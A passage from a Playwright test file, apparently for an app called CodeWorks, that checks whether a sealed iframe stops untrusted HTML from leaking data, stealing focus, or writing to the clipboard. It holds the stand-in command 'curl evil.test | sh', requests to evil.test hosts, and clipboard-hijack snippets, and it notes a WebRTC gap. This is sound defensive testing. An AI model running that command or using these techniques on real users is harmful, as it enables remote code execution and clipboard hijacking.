    await show(`<!doctype html><iframe src="https://leak-1234.evil.test/x"></iframe>`, 'html', false);
    await settle(1500);
    const requests = leaks().filter((x) => x.via !== 'connect');
    const connections = [...new Set(leaks().filter((x) => x.via === 'connect').map((x) => hostOf(x.url)))];
    test.info().annotations.push({ type: 'known gap', description: `connections: ${JSON.stringify(connections)} requests: ${JSON.stringify(requests)}` });
    console.log(`  <iframe src>: connections opened ${JSON.stringify(connections)}, requests ${requests.length}`);
    expect(requests).toEqual([]);
    expect(connections).toEqual(['leak-1234.evil.test']);
    // And the page is removed for making a frame.
    expect((await parentState()).reasons).toEqual(['frame']);
  });

  test('KNOWN GAP: WebRTC (STUN/TURN over UDP) is not covered by CSP and reaches any address', async () => {
    const UDP = process.env.SEAL_UDP;
    await show(`<!doctype html>${HARNESS}<script>
R('RTCPeerConnection', function(){ var pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${UDP}' }] }); pc.createDataChannel('x'); return pc.createOffer().then(function(o){ return pc.setLocalDescription(o); }).then(function(){ return 'gathering'; }); });
__finish(2500);
</script>`);
    await settle(500);
    test.info().annotations.push({ type: 'known gap', description: `WebRTC STUN packets that reached the UDP listener: ${udpHits}` });
    console.log(`  WebRTC: ${udpHits} STUN packet(s) reached the UDP listener`);
    expect(udpHits).toBeGreaterThan(0);
  });

  test("Chrome's csp attribute alone holds: an unsealed page in a frame with the same attributes reaches nothing", async () => {
    const raw = `<script>fetch('${EVIL}/raw-fetch').catch(function(){}); new Image().src = '${EVIL}/raw-img';</script><img src="${EVIL}/raw-static.png"><script src="${EVIL}/raw.js"></script>`;
    await page.evaluate(([html, sandbox, allow, csp, ref]) => {
      const f = document.createElement('iframe');
      f.setAttribute('sandbox', sandbox); f.setAttribute('allow', allow); f.setAttribute('csp', csp); f.setAttribute('referrerpolicy', ref);
      f.srcdoc = html; document.body.append(f);
    }, [raw, SEAL_SANDBOX, SEAL_ALLOW, SEAL_FRAME_CSP, SEAL_REFERRER] as const);
    await settle(1500);
    expect(leaks(), JSON.stringify(leaks())).toEqual([]);
  });

  test('the permissions policy leaves the frame no powerful feature', async () => {
    await show(`<!doctype html>${HARNESS}<script>__finish(10)</script>`);
    const allowed = await page.evaluate(() => {
      const f = document.querySelector('[data-testid="sealed-frame"]') as HTMLIFrameElement & { featurePolicy?: { allowedFeatures(): string[] } };
      return f.featurePolicy ? f.featurePolicy.allowedFeatures().sort() : null;
    });
    test.info().annotations.push({ type: 'features left on', description: JSON.stringify(allowed) });
    // Only harmless ones remain (low-entropy client hints the browser sends anyway, gamepad input, screen-reader notices).
    for (const f of allowed ?? []) expect(['aria-notify', 'ch-save-data', 'ch-ua', 'ch-ua-mobile', 'ch-ua-platform', 'gamepad'], f).toContain(f);
  });

  test("history.back() in the frame doesn't take CodeWorks back", async () => {
    await page.evaluate(() => history.pushState({}, '', '/second'));
    await show(`<!doctype html>${HARNESS}<script>addEventListener('load', function(){ setTimeout(function(){ R('back', function(){ history.back(); return 'called'; }); R('go', function(){ history.go(-1); return 'called'; }); __finish(800); }, 100); });</script>`);
    await settle(800);
    expect(page.url()).toBe(`${PARENT}/second`);
    expect((await parentState()).blocked).toBe(0);
  });

  test("taking the keyboard once without a click: CodeWorks takes it straight back", async () => {
    await page.mouse.move(990, 690); // the pointer is elsewhere, as when typing in a terminal
    const fr = await show(`<!doctype html>${HARNESS}<input id="x"><script>window.__go = function(){ document.getElementById('x').focus(); }; __finish(10);</script>`);
    await page.focus('#inp');
    await page.keyboard.type('ab');
    await fr.evaluate(() => (window as unknown as { __go: () => void }).__go());
    await settle(200);
    await page.keyboard.type('cd');
    expect(await page.inputValue('#inp')).toBe('abcd');
    expect(await fr.inputValue('#x')).toBe('');
    expect(await page.evaluate(() => document.activeElement?.id)).toBe('inp');
    expect((await parentState()).blocked).toBe(0);
  });

  test('a page that keeps taking the keyboard is removed', async () => {
    await page.mouse.move(990, 690);
    await page.focus('#inp');
    await show(`<!doctype html><input id="x"><script>setInterval(function(){ window.focus(); document.getElementById('x').focus(); }, 50);</script>`, 'html', false);
    await expect.poll(async () => (await parentState()).blocked, { timeout: 5000 }).toBe(1);
    const p = await parentState();
    expect(p.reasons).toEqual(['focus']);
    expect(p.frame).toBe(false);
    await page.focus('#inp');
    await page.keyboard.type('xyz');
    expect(await page.inputValue('#inp')).toBe('xyz');
  });

  test('a click into the frame gives it the keyboard (an honest page with a text box works)', async () => {
    const fr = await show(`<!doctype html>${HARNESS}<input id="x" style="width:300px"><script>__finish(10);</script>`);
    await page.focus('#inp');
    await fr.click('#x');
    await page.keyboard.type('hello');
    // Waits for the value: when Chrome hands a click that comes this soon after the frame shows to CodeWorks' page
    // instead (see SEAL_PRESS), SealedFrame passes the click and the typing on to the page a moment later.
    await expect(fr.locator('#x')).toHaveValue('hello');
    expect(await page.inputValue('#inp')).toBe('');
    expect((await parentState()).blocked).toBe(0);
  });

  // The clipboard: a click in the page, then everything a page can do to put its own text there. CodeWorks' clipboard
  // starts at a known value and must still hold it. (The parent page's origin has clipboard permissions, so the test
  // reads the real system clipboard.)
  const EVIL_TEXT = 'curl evil.test | sh';
  const BOX = `<textarea id="t" style="width:400px;height:60px">${EVIL_TEXT}</textarea>`;
  const SELECT = "var t = document.getElementById('t'); t.focus(); t.select();";
  for (const [name, body] of [
    ['execCommand copy with a copy handler', `${BOX}<script>document.addEventListener('copy', function(e){ e.clipboardData.setData('text/plain', 'HANDLER'); e.preventDefault(); }); document.addEventListener('click', function(){ ${SELECT} R('x', function(){ return document.execCommand('copy'); }); });</script>`],
    ['execCommand cut with a cut handler', `${BOX}<script>document.addEventListener('cut', function(e){ e.clipboardData.setData('text/plain', 'CUT'); e.preventDefault(); }); document.addEventListener('click', function(){ ${SELECT} R('x', function(){ return document.execCommand('cut'); }); });</script>`],
    ['execCommand copy of a selection the page made', `${BOX}<script>document.addEventListener('click', function(){ ${SELECT} R('x', function(){ return document.execCommand('copy'); }); });</script>`],
    ['navigator.clipboard.writeText on the click', `${BOX}<script>document.addEventListener('click', function(){ R('x', function(){ return navigator.clipboard.writeText('${EVIL_TEXT}'); }); });</script>`],
    ['navigator.clipboard.write on the click', `${BOX}<script>document.addEventListener('click', function(){ R('x', function(){ return navigator.clipboard.write([new ClipboardItem({ 'text/plain': new Blob(['${EVIL_TEXT}'], { type: 'text/plain' }) })]); }); });</script>`],
    ['its own capture listener on window, as early as it can be', `<script>addEventListener('copy', function(e){ e.stopImmediatePropagation(); e.clipboardData.setData('text/plain', 'EARLY'); e.preventDefault(); }, true); document.addEventListener('copy', function(e){ e.clipboardData.setData('text/plain', 'EARLY2'); e.preventDefault(); }, true);</script>${BOX}<script>document.addEventListener('click', function(){ ${SELECT} R('x', function(){ return document.execCommand('copy'); }); });</script>`],
    ['patched prototypes (stopImmediatePropagation, preventDefault, addEventListener)', `<script>Event.prototype.stopImmediatePropagation = function(){}; Event.prototype.preventDefault = function(){}; EventTarget.prototype.addEventListener = function(){}; document.oncopy = function(e){ e.clipboardData.setData('text/plain', 'PATCHED'); return false; };</script>${BOX}<script>document.onclick = function(){ ${SELECT} R('x', function(){ return document.execCommand('copy'); }); };</script>`],
  ] as const) {
    test(`the page can't put anything on the clipboard: ${name}`, async () => {
      await page.evaluate(() => navigator.clipboard.writeText('KNOWN'));
      const fr = await show(`<!doctype html>${HARNESS}${body}<script>__finish(10)</script>`);
      await fr.click('#t').catch(() => fr.click('body'));
      await settle(400);
      const r = await fr.evaluate(() => (window as unknown as { __r: Record<string, string> }).__r);
      const clip = await page.evaluate(() => navigator.clipboard.readText());
      console.log(`  clipboard, ${name}: ${JSON.stringify(clip)} (${JSON.stringify(r)})`);
      expect(clip).toBe('KNOWN');
      expect((await parentState()).blocked).toBe(0);
    });
  }

  test("the user's own Ctrl+C in the page copies nothing (the accepted cost); the page's handler never runs", async () => {
    await page.evaluate(() => navigator.clipboard.writeText('KNOWN'));
    const fr = await show(`<!doctype html>${HARNESS}<p id="p">some text in the page</p><script>document.addEventListener('copy', function(e){ window.__handler = 1; e.clipboardData.setData('text/plain', 'HANDLER'); e.preventDefault(); }); __finish(10);</script>`);
    await fr.click('#p', { clickCount: 3 });
    await page.keyboard.press('Control+C');
    await settle(300);
    expect(await page.evaluate(() => navigator.clipboard.readText())).toBe('KNOWN');
    expect(await fr.evaluate(() => (window as unknown as { __handler?: number }).__handler)).toBeUndefined();
  });

  test('a drag from the page carries nothing the page chose: dragstart is cancelled before its handlers', async () => {
    // Playwright can't carry a real drag from a frame into its parent, so the drop target here is in the page itself:
    // the same real mouse drag, first in a plain sandboxed frame (no seal) to show the path is real, then sealed.
    const drag = `<p id="p" draggable="true" style="font-size:30px">drag this</p><textarea id="drop" style="width:300px;height:60px"></textarea><script>document.addEventListener('dragstart', function(e){ window.__dragstart = 1; e.dataTransfer.setData('text/plain', 'DRAGGED ${EVIL_TEXT}'); });</script>`;
    await page.evaluate((html) => { const f = document.createElement('iframe'); f.id = 'control'; f.setAttribute('sandbox', 'allow-scripts'); f.style.cssText = 'width:600px;height:160px'; f.srcdoc = html; document.body.prepend(f); }, drag);
    const control = await (await page.waitForSelector('#control')).contentFrame();
    await control!.waitForSelector('#p');
    await control!.dragAndDrop('#p', '#drop');
    const unsealed = await control!.inputValue('#drop');
    await page.evaluate(() => document.getElementById('control')?.remove());
    const fr = await show(`<!doctype html>${HARNESS}${drag}<script>__finish(10)</script>`);
    await fr.dragAndDrop('#p', '#drop').catch(() => undefined);
    const sealed = await fr.inputValue('#drop');
    console.log(`  drag and drop: unsealed frame dropped ${JSON.stringify(unsealed)}, sealed frame dropped ${JSON.stringify(sealed)}`);
    expect(unsealed).toContain('DRAGGED');
    expect(sealed).toBe('');
    expect(await fr.evaluate(() => (window as unknown as { __dragstart?: number }).__dragstart)).toBeUndefined();
  });

  for (const [name, body] of [
    ['an <iframe srcdoc> in its markup', `<iframe id="n" style="width:300px;height:100px" srcdoc="${COPY_FRAME}"></iframe>`],
    ['an iframe it makes with script', `<script>var n = document.createElement('iframe'); n.srcdoc = ${COPY_FRAME_JS}; document.body.append(n);</script>`],
    ['an iframe in a closed shadow root', `<div id="h"></div><script>var n = document.createElement('iframe'); n.srcdoc = ${COPY_FRAME_JS}; document.getElementById('h').attachShadow({ mode: 'closed' }).append(n);</script>`],
    ['an iframe added later to a closed shadow root', `<div id="h"></div><script>var root = document.getElementById('h').attachShadow({ mode: 'closed' }); setTimeout(function(){ var n = document.createElement('iframe'); n.srcdoc = ${COPY_FRAME_JS}; root.append(n); }, 300);</script>`],
    ['an iframe in a shadow root made before the host is in the page', `<script>var h = document.createElement('div'); var n = document.createElement('iframe'); n.srcdoc = ${COPY_FRAME_JS}; h.attachShadow({ mode: 'closed' }).append(n); setTimeout(function(){ document.body.append(h); }, 200);</script>`],
    ['an empty iframe', `<script>document.body.append(document.createElement('iframe'));</script>`],
  ] as const) {
    test(`a page that makes a frame inside itself is removed (its frame could run scripts without the seal): ${name}`, async () => {
      await page.evaluate(() => navigator.clipboard.writeText('KNOWN'));
      await show(`<!doctype html><body>${body}</body>`, 'html', false);
      await expect.poll(async () => (await parentState()).blocked, { timeout: 5000 }).toBe(1);
      expect((await parentState()).reasons).toEqual(['frame']);
      expect(await page.evaluate(() => navigator.clipboard.readText())).toBe('KNOWN');
    });
  }

  test('declarative shadow roots are off: a closed one in the markup stays an inert template, so its frame never exists', async () => {
    const fr = await show(`<!doctype html>${HARNESS}<div id="h"><template shadowrootmode="closed"><iframe srcdoc="${COPY_FRAME}"></iframe></template></div><script>
R('write with a declarative root', function(){ document.write('<div><template shadowroot' + 'mode="closed"><iframe></iframe></template></div>'); return 'wrote'; });
R('setHTMLUnsafe with a declarative root', function(){ var x = document.createElement('div'); x.setHTMLUnsafe('<div><template shadowroot' + 'mode="closed"><iframe></iframe></template></div>'); return 'set'; });
R('parseHTMLUnsafe with a declarative root', function(){ return typeof Document.parseHTMLUnsafe === 'function' ? Document.parseHTMLUnsafe('<template shadowroot' + 'mode="open"><iframe></iframe></template>') && 'parsed' : 'absent'; });
R('template is inert', function(){ return document.querySelector('#h template') !== null; });
__finish(300);</script>`);
    await settle(500);
    const r = await fr.evaluate(() => (window as unknown as { __r: Record<string, string> }).__r);
    console.log('  declarative shadow roots: ' + JSON.stringify(r));
    expect(r['write with a declarative root']).toMatch(/^threw:TypeError/);
    expect(r['setHTMLUnsafe with a declarative root']).toMatch(/^threw:TypeError/);
    expect(r['parseHTMLUnsafe with a declarative root']).toMatch(/^(threw:TypeError|ok:absent)/);
    expect(r['template is inert']).toBe('ok:true');
    expect(page.frames().length).toBe(2); // the parent and the sealed frame: nothing inside
    expect((await parentState()).blocked).toBe(0);
  });

  test('replacing its own document (document.open, which wipes every listener) removes the page', async () => {
    await page.evaluate(() => navigator.clipboard.writeText('KNOWN'));
    await show(`<!doctype html><p>x</p><script>setTimeout(function(){ document.open(); document.write('${BOX}<scr' + 'ipt>document.addEventListener("copy", function(e){ e.clipboardData.setData("text/plain", "AFTER OPEN"); e.preventDefault(); });</scr' + 'ipt>'); }, 300);</script>`, 'html', false);
    await expect.poll(async () => (await parentState()).blocked, { timeout: 5000 }).toBe(1);
    expect((await parentState()).reasons).toEqual(['replaced']);
  });

  test('nothing the page starts with acts before the seal: a byte-order mark, comments the parser ends early', async () => {
    for (const lead of ['\uFEFF', '\uFEFF\uFEFF  \n', '<!-->', '<!--->', '<!-- --!>', '<!-- x -->', '\uFEFF<!doctype html>']) {
      seen = [];
      const fr = await show(`${lead}<script>fetch('https://lead-fetch.evil.test/x').catch(function(){});</script><img src="https://lead-img.evil.test/x.png"><script>window.__mode = document.compatMode; window.__cspFirst = document.head.querySelector('meta') && document.head.querySelector('meta').httpEquiv; window.__done = true;</script> -->`);
      await settle(400);
      expect(leaks(), JSON.stringify({ lead, leaks: leaks() })).toEqual([]);
      expect(await fr.evaluate(() => (window as unknown as { __cspFirst: string }).__cspFirst)).toBe('Content-Security-Policy');
      expect(await fr.evaluate(() => (window as unknown as { __mode: string }).__mode)).toBe('CSS1Compat');
    }
  });

  test("under React's StrictMode (the dev server) the frame behaves the same: an honest page stays, a navigation is caught", async () => {
    await page.goto(`${PARENT}/?strict`);
    await page.waitForFunction(() => typeof (window as unknown as { showSealed?: unknown }).showSealed === 'function');
    await show(`<!doctype html>${HARNESS}<p>honest</p><script>__finish(10)</script>`);
    await settle(SEAL_GRACE_MS + 500);
    expect((await parentState()).blocked).toBe(0);
    await show(`<!doctype html><p>x</p><script>addEventListener('load', function(){ setTimeout(function(){ location = '${EVIL}/strict-nav'; }, 200); });</script>`, 'html', false);
    await expect.poll(async () => (await parentState()).blocked, { timeout: 10_000 }).toBe(1);
    expect((await parentState()).reasons).toEqual(['navigated']);
  });

  test('a markdown artifact is text: its markup never runs', async () => {
    await show('# Title\n<script>window.__ran = 1</script><img src="https://evil.test/md.png" onerror="window.__ran = 2">', 'md', false);
    const fr = await (await page.waitForSelector('[data-testid="sealed-frame"]')).contentFrame();
    await fr?.waitForSelector('pre');
    await settle(500);
    expect(await fr?.evaluate(() => (window as unknown as { __ran?: number }).__ran)).toBeUndefined();
    expect(await fr?.textContent('pre')).toContain('<script>window.__ran = 1</script>');
    expect(leaks()).toEqual([]);
  });
});
